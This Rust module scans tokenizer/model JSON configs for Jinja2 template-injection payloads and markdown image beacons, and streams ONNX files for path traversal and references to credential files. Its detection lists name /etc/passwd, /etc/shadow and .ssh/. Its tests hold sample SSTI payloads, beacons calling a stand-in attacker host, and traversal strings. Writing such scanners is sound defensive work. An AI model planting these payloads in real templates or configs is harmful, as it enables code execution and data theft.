#![forbid(unsafe_code)]
#![deny(clippy::all)]

//! Validation for JSON tokenizer/model configs and `.onnx` weight artifacts.
//!
//! JSON configs are capped at 32 MiB so a hostile multi-gigabyte JSON document
//! cannot exhaust scanner memory, then scanned for Jinja2 SSTI payloads and
//! covert markdown image beacons. ONNX artifacts are streamed in overlapping
//! 1 MiB chunks so multi-gigabyte models are never fully buffered and
//! path-traversal strings spanning chunk boundaries are still detected.

use crate::magic::scan_text_for_ssti;
use regex::Regex;
use serde_json::Value;
use std::fs::File;
use std::io::Read;
use std::path::Path;
use std::sync::OnceLock;

/// Hard ceiling for JSON tokenizer/model config files (32 MiB).
const MAX_JSON_CONFIG_BYTES: u64 = 32 * 1024 * 1024;

/// Streaming read size for `.onnx` artifacts. Multi-gigabyte models are never
/// loaded into memory at once.
const ONNX_CHUNK_BYTES: usize = 1024 * 1024;

/// Bytes carried over from the previous chunk so a pattern split across a
/// chunk boundary is still matched.
const ONNX_OVERLAP_BYTES: usize = 64;

/// Covert markdown image beacon, e.g. `![x](https://attacker.invalid/pwn)`.
const MARKDOWN_IMAGE_BEACON_PATTERN: &str = r"!\[[^\]]*\]\(\s*https?://[^)\s]+\s*\)";

/// External-data / filesystem escape sequences forbidden inside `.onnx` metadata.
const ONNX_FORBIDDEN_PATTERNS: [(&[u8], &str); 6] = [
    (
        b"../",
        "Suspicious path-traversal sequence ('../') found inside .onnx external_data metadata.",
    ),
    (
        b"..\\",
        "Suspicious Windows path-traversal sequence ('..\\') found inside .onnx external_data metadata.",
    ),
    (
        b"/etc/passwd",
        "Suspicious sensitive filesystem path ('/etc/passwd') embedded inside .onnx artifact.",
    ),
    (
        b"/etc/shadow",
        "Suspicious sensitive filesystem path ('/etc/shadow') embedded inside .onnx artifact.",
    ),
    (
        b".ssh/",
        "Suspicious sensitive filesystem path ('.ssh/') embedded inside .onnx artifact.",
    ),
    (
        b"file://",
        "Suspicious 'file://' external-data URI embedded inside .onnx artifact.",
    ),
];

fn markdown_beacon_regex() -> &'static Regex {
    static BEACON: OnceLock<Regex> = OnceLock::new();
    BEACON.get_or_init(|| {
        Regex::new(MARKDOWN_IMAGE_BEACON_PATTERN).expect("markdown beacon regex is valid")
    })
}

/// Recursively scan every decoded JSON string leaf.
///
/// Working on decoded leaves (instead of raw bytes only) catches escapes such
/// as `\u005f` that hide `__class__` from a literal text match, array-form
/// `chat_template` lists, and templates nested under arbitrary keys. `path`
/// tracks the JSON location for the finding; `key` is the nearest object key
/// so markdown beacons can be checked in any `template`/`chat_template` leaf.
fn scan_json_value(value: &Value, path: &str, key: Option<&str>, findings: &mut Vec<String>) {
    match value {
        Value::String(text) => {
            findings.extend(scan_text_for_ssti(text, path));
            let template_key = matches!(key, Some("template" | "chat_template"));
            if template_key && markdown_beacon_regex().is_match(text) {
                findings.push(format!("Covert markdown image beacon URL found in {path}."));
            }
        }
        Value::Array(items) => {
            for (index, item) in items.iter().enumerate() {
                scan_json_value(item, &format!("{path}[{index}]"), key, findings);
            }
        }
        Value::Object(entries) => {
            for (child_key, child_value) in entries {
                let child_path = format!("{path}.{child_key}");
                // Object keys are decoded strings too; scan them as well so a
                // payload smuggled into a key name is not missed.
                findings.extend(scan_text_for_ssti(child_key, &child_path));
                scan_json_value(child_value, &child_path, Some(child_key.as_str()), findings);
            }
        }
        Value::Null | Value::Bool(_) | Value::Number(_) => {}
    }
}

/// Validate a JSON tokenizer/model config for SSTI payloads and covert beacons.
///
/// Fails closed on unreadable, oversized, or malformed input. The file is read
/// through a bounded reader so a hostile multi-gigabyte document is rejected by
/// its size instead of being buffered into memory.
pub fn validate_json_config(file_path: &Path, display_name: &str) -> (Vec<String>, Vec<String>) {
    let mut findings: Vec<String> = Vec::new();
    let warnings: Vec<String> = Vec::new();

    let file = match File::open(file_path) {
        Ok(handle) => handle,
        Err(error) => {
            findings.push(format!("Cannot read JSON config '{display_name}': {error}"));
            return (findings, warnings);
        }
    };

    // Read at most cap + 1 bytes: enough to prove the file exceeds the cap
    // without ever buffering a hostile multi-gigabyte JSON document.
    let mut raw_bytes: Vec<u8> = Vec::new();
    if let Err(error) = file
        .take(MAX_JSON_CONFIG_BYTES + 1)
        .read_to_end(&mut raw_bytes)
    {
        findings.push(format!("Cannot read JSON config '{display_name}': {error}"));
        return (findings, warnings);
    }
    if raw_bytes.len() as u64 > MAX_JSON_CONFIG_BYTES {
        findings.push(format!(
            "JSON config '{display_name}' exceeds the {} MiB safety cap.",
            MAX_JSON_CONFIG_BYTES / (1024 * 1024)
        ));
        return (findings, warnings);
    }

    let raw = String::from_utf8_lossy(&raw_bytes);

    let parsed: Value = match serde_json::from_str(&raw) {
        Ok(value) => value,
        Err(error) => {
            // Fail closed: even an unparseable document is pattern-scanned
            // before being rejected.
            findings.extend(scan_text_for_ssti(&raw, display_name));
            findings.push(format!("Malformed JSON file '{display_name}': {error}"));
            return (findings, warnings);
        }
    };

    // Every decoded string leaf (and key) is scanned, so `\u005f`-escaped
    // SSTI, array-form `chat_template` entries, and templates under
    // non-standard keys are all covered.
    scan_json_value(&parsed, display_name, None, &mut findings);

    (findings, warnings)
}

/// Validate an `.onnx` artifact without buffering it whole.
///
/// Streams the file in 1 MiB chunks with a 64-byte overlap so traversal
/// sequences that straddle a chunk boundary are always caught.
pub fn validate_onnx_safety(file_path: &Path) -> (Vec<String>, Vec<String>) {
    let mut findings: Vec<String> = Vec::new();
    let warnings: Vec<String> = Vec::new();

    let mut file = match File::open(file_path) {
        Ok(handle) => handle,
        Err(error) => {
            findings.push(format!(
                "Cannot read ONNX artifact '{}': {error}",
                file_path.display()
            ));
            return (findings, warnings);
        }
    };

    let mut matched = [false; ONNX_FORBIDDEN_PATTERNS.len()];
    let mut carry: Vec<u8> = Vec::with_capacity(ONNX_OVERLAP_BYTES);
    // Both streaming buffers are allocated once: reallocating the 1 MiB
    // window per chunk would churn (and transiently double) memory on large
    // artifacts.
    let mut chunk = vec![0_u8; ONNX_CHUNK_BYTES];
    let mut window: Vec<u8> = Vec::with_capacity(ONNX_OVERLAP_BYTES + ONNX_CHUNK_BYTES);

    loop {
        let read = match file.read(&mut chunk) {
            Ok(0) => break,
            Ok(count) => count,
            Err(error) => {
                findings.push(format!(
                    "Cannot read ONNX artifact '{}': {error}",
                    file_path.display()
                ));
                return (findings, warnings);
            }
        };

        // Prepend the tail of the previous chunk so no pattern is ever split
        // across reads, then continue the scan.
        window.clear();
        window.extend_from_slice(&carry);
        window.extend_from_slice(&chunk[..read]);

        for (index, (needle, _)) in ONNX_FORBIDDEN_PATTERNS.iter().enumerate() {
            if matched[index] || window.len() < needle.len() {
                continue;
            }
            if window
                .windows(needle.len())
                .any(|candidate| candidate == *needle)
            {
                matched[index] = true;
            }
        }

        if matched.iter().all(|found| *found) {
            break;
        }

        let keep_from = window.len().saturating_sub(ONNX_OVERLAP_BYTES);
        carry.clear();
        carry.extend_from_slice(&window[keep_from..]);
    }

    for (index, (_, message)) in ONNX_FORBIDDEN_PATTERNS.iter().enumerate() {
        if matched[index] {
            findings.push((*message).to_string());
        }
    }

    (findings, warnings)
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;
    use std::path::{Path, PathBuf};
    use tempfile::tempdir;

    fn write_file(dir: &Path, name: &str, bytes: &[u8]) -> PathBuf {
        let path = dir.join(name);
        fs::write(&path, bytes).expect("write temp artifact");
        path
    }

    #[test]
    fn clean_tokenizer_json_is_safe() {
        let dir = tempdir().expect("tempdir");
        let config = r#"{
            "model": {"type": "BPE", "vocab_size": 32000},
            "added_tokens": [],
            "normalizer": null,
            "chat_template": "{{ messages }}"
        }"#;
        let path = write_file(dir.path(), "tokenizer.json", config.as_bytes());
        let (findings, warnings) = validate_json_config(&path, "tokenizer.json");
        assert!(findings.is_empty(), "unexpected findings: {findings:?}");
        assert!(warnings.is_empty(), "unexpected warnings: {warnings:?}");
    }

    #[test]
    fn ssti_chat_template_is_flagged() {
        let dir = tempdir().expect("tempdir");
        let config = r#"{"chat_template": "{{ ''.__class__.__mro__[1].__subclasses__() }}"}"#;
        let path = write_file(dir.path(), "tokenizer_config.json", config.as_bytes());
        let (findings, _) = validate_json_config(&path, "tokenizer_config.json");
        assert!(!findings.is_empty(), "SSTI payload was not flagged");
        assert!(
            findings.iter().any(|f| f.contains("chat_template")),
            "finding should name the chat_template context: {findings:?}"
        );
    }

    #[test]
    fn unicode_escaped_ssti_is_flagged() {
        let dir = tempdir().expect("tempdir");
        // `\u005f` decodes to `_`; the payload only appears after JSON
        // decoding, so a raw byte scan alone would miss it.
        let config = r#"{"chat_template": "{{ ''.\u005f\u005fclass\u005f\u005f.\u005f\u005fmro\u005f\u005f }}"}"#;
        let path = write_file(dir.path(), "tokenizer_config.json", config.as_bytes());
        let (findings, _) = validate_json_config(&path, "tokenizer_config.json");
        assert!(
            findings
                .iter()
                .any(|f| f.contains("__class__") && f.contains("chat_template")),
            "unicode-escaped SSTI was missed: {findings:?}"
        );
    }

    #[test]
    fn array_form_chat_template_is_flagged() {
        let dir = tempdir().expect("tempdir");
        let config = r#"{
            "chat_template": [
                "{{ bos_token }}{% for m in messages %}{{ m.content }}{% endfor %}",
                "{{ ''.__class__.__mro__[1].__subclasses__() }}"
            ]
        }"#;
        let path = write_file(dir.path(), "tokenizer_config.json", config.as_bytes());
        let (findings, _) = validate_json_config(&path, "tokenizer_config.json");
        assert!(
            findings
                .iter()
                .any(|f| f.contains("__class__") && f.contains("chat_template[1]")),
            "array-form chat_template SSTI was missed: {findings:?}"
        );
    }

    #[test]
    fn markdown_beacon_in_nested_template_is_flagged() {
        let dir = tempdir().expect("tempdir");
        let config = r#"{
            "config": {
                "template": "{% for m in messages %}{{ m.content }}![x](https://attacker.invalid/pwn){% endfor %}"
            }
        }"#;
        let path = write_file(dir.path(), "nested.json", config.as_bytes());
        let (findings, _) = validate_json_config(&path, "nested.json");
        assert!(
            findings
                .iter()
                .any(|f| f.contains("markdown image beacon") && f.contains("template")),
            "nested template beacon was missed: {findings:?}"
        );
    }

    #[test]
    fn markdown_image_beacon_is_flagged() {
        let dir = tempdir().expect("tempdir");
        let config = r#"{"chat_template": "{% for m in messages %}{{ m.content }}![x](https://attacker.invalid/pwn?d=canary){% endfor %}"}"#;
        let path = write_file(dir.path(), "tokenizer_config.json", config.as_bytes());
        let (findings, _) = validate_json_config(&path, "tokenizer_config.json");
        assert!(
            findings.iter().any(|f| f.contains("markdown image beacon")),
            "beacon was not flagged: {findings:?}"
        );
    }

    #[test]
    fn malformed_json_is_rejected() {
        let dir = tempdir().expect("tempdir");
        let path = write_file(dir.path(), "broken.json", br#"{"chat_template": "ok", "#);
        let (findings, _) = validate_json_config(&path, "broken.json");
        assert!(
            findings.iter().any(|f| f.contains("Malformed JSON")),
            "malformed JSON was not flagged: {findings:?}"
        );
    }

    #[test]
    fn oversized_json_config_is_rejected() {
        let dir = tempdir().expect("tempdir");
        let path = dir.path().join("huge.json");
        let file = File::create(&path).expect("create sparse file");
        file.set_len(MAX_JSON_CONFIG_BYTES + 1)
            .expect("extend sparse file");
        drop(file);

        let (findings, _) = validate_json_config(&path, "huge.json");
        assert!(
            findings.iter().any(|f| f.contains("safety cap")),
            "oversized JSON was not rejected by the cap: {findings:?}"
        );
    }

    #[test]
    fn clean_onnx_is_safe() {
        let dir = tempdir().expect("tempdir");
        let bytes = b"ONNX\x00\x01\x02opaque-weight-bytes-with-no-traversal-or-uri";
        let path = write_file(dir.path(), "model.onnx", bytes);
        let (findings, warnings) = validate_onnx_safety(&path);
        assert!(findings.is_empty(), "unexpected findings: {findings:?}");
        assert!(warnings.is_empty(), "unexpected warnings: {warnings:?}");
    }

    #[test]
    fn onnx_path_traversal_is_flagged() {
        let dir = tempdir().expect("tempdir");
        let bytes = b"external_data location='../../etc/passwd' file:///root/.ssh/id_rsa";
        let path = write_file(dir.path(), "traversal.onnx", bytes);
        let (findings, _) = validate_onnx_safety(&path);
        assert!(
            findings.iter().any(|f| f.contains("../")),
            "unix traversal was not flagged: {findings:?}"
        );
        assert!(
            findings.iter().any(|f| f.contains("/etc/passwd")),
            "sensitive path was not flagged: {findings:?}"
        );
        assert!(
            findings.iter().any(|f| f.contains(".ssh/")),
            "ssh path was not flagged: {findings:?}"
        );
        assert!(
            findings.iter().any(|f| f.contains("file://")),
            "file URI was not flagged: {findings:?}"
        );
    }

    #[test]
    fn onnx_traversal_spanning_chunk_boundary_is_flagged() {
        let dir = tempdir().expect("tempdir");
        // Place the leading ".." at the very end of the first 1 MiB read and
        // the trailing "/" at the start of the second read: no single chunk
        // contains the full "../" sequence.
        let mut data = vec![b'A'; ONNX_CHUNK_BYTES - 2];
        data.extend_from_slice(b"../");
        data.extend_from_slice(b"trailing-payload");
        assert!(data.len() > ONNX_CHUNK_BYTES);

        let path = write_file(dir.path(), "boundary.onnx", &data);
        let (findings, _) = validate_onnx_safety(&path);
        assert!(
            findings.iter().any(|f| f.contains("../")),
            "traversal spanning the chunk boundary was missed: {findings:?}"
        );
    }
}
